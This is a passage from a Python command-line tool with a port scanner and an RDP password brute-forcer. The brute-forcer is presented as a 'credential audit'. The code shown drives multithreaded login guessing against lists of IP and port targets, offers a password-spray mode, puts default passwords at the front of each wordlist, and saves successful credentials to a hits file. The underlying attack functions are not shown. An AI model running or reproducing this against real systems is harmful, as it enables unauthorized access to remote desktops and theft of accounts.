            extras = [(name, p) for p in DEFAULT_PASSWORDS]
            base = extras + base
        return base, info

    rdp_stats["total"] = len(targets)

    hits_file = os.path.join(os.path.dirname(os.path.abspath(__file__)), "rdp_hits.txt")
    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with open(hits_file, "a") as f:
        f.write(f"\n{'='*60}\n")
        f.write(f"RDP Audit started: {timestamp}\n")
        f.write(f"Targets: {len(targets)} | Mode: {'Spray' if spray_mode else 'Full'}\n")
        f.write(f"{'='*60}\n")

    console.print()
    console.print(f"  [bold yellow]⚡[/bold yellow] Starting on [cyan]{len(targets)}[/cyan] targets...  [dim](Press q/Ctrl+D to stop)[/dim]")
    console.print()

    stop_event.clear()
    listener = threading.Thread(target=_keyboard_listener, daemon=True)
    listener.start()

    with Live(console=console, refresh_per_second=6, transient=False) as live:
        with ThreadPoolExecutor(max_workers=actual_workers) as executor:
            futures = []
            for ip, port in targets:
                wl, tinfo = _build_target_wordlist(ip, port)
                future = executor.submit(brute_target, ip, port, wl, hits_file, tinfo)
                futures.append(future)

            pending = set(futures)
            _last_ui = 0.0

            while pending:
                if stop_event.is_set():
                    live.stop()
                    console.print("\n  [bold yellow]⚠[/bold yellow] RDP audit stopped by user")
                    executor.shutdown(wait=False, cancel_futures=True)
                    break

                _done, pending = wait(pending, timeout=0.1, return_when=FIRST_COMPLETED)

                now = time.monotonic()
                if now - _last_ui >= 0.167:
                    layout = Layout()
                    layout.split_column(
                        Layout(build_rdp_stats_panel(), size=6),
                        Layout(build_rdp_table()),
                    )
                    live.update(layout)
                    _last_ui = now

        layout = Layout()
        layout.split_column(
            Layout(build_rdp_stats_panel(), size=6),
            Layout(build_rdp_table()),
        )
        live.update(layout)

    console.print()
    console.print(Panel(
        f"[bold green]RDP Audit Complete![/bold green]\n\n"
        f"Targets: [cyan]{len(targets)}[/cyan]  |  "
        f"Hits: [green]{rdp_stats['success']}[/green]  |  "
        f"Failed: [red]{rdp_stats['failed']}[/red]\n\n"
        f"Results saved to: [white]{hits_file}[/white]",
        border_style="green",
        box=box.DOUBLE,
        padding=(1, 2),
    ))


def main():
    while True:
        console.clear()
        show_banner()

        menu = Table(
            box=box.ROUNDED,
            border_style="cyan",
            show_header=False,
            padding=(0, 3),
            expand=False,
        )
        menu.add_column(style="bold cyan", min_width=5)
        menu.add_column(style="white", min_width=35)
        menu.add_row("[1]", "Port Scanner  [dim](TCP/UDP)[/dim]")
        menu.add_row("[2]", "RDP Brute Force  [dim](Credential Audit)[/dim]")
        menu.add_row("[3]", "Exit")

        console.print(Align.center(menu))
        console.print()

        choice = console.input("  [bold cyan]➜[/bold cyan] [white]Select option:[/white] ").strip()

        if choice == "1":
            run_port_scanner()
            console.input("\n  [dim]Press Enter to continue...[/dim]")
        elif choice == "2":
            run_rdp_brute()
            console.input("\n  [dim]Press Enter to continue...[/dim]")
        elif choice == "3":
            console.print("\n  [bold cyan]Goodbye![/bold cyan]\n")
            break
        else:
            console.print("  [bold red]✗[/bold red] Invalid option.")
            time.sleep(1)


if __name__ == "__main__":
    main()
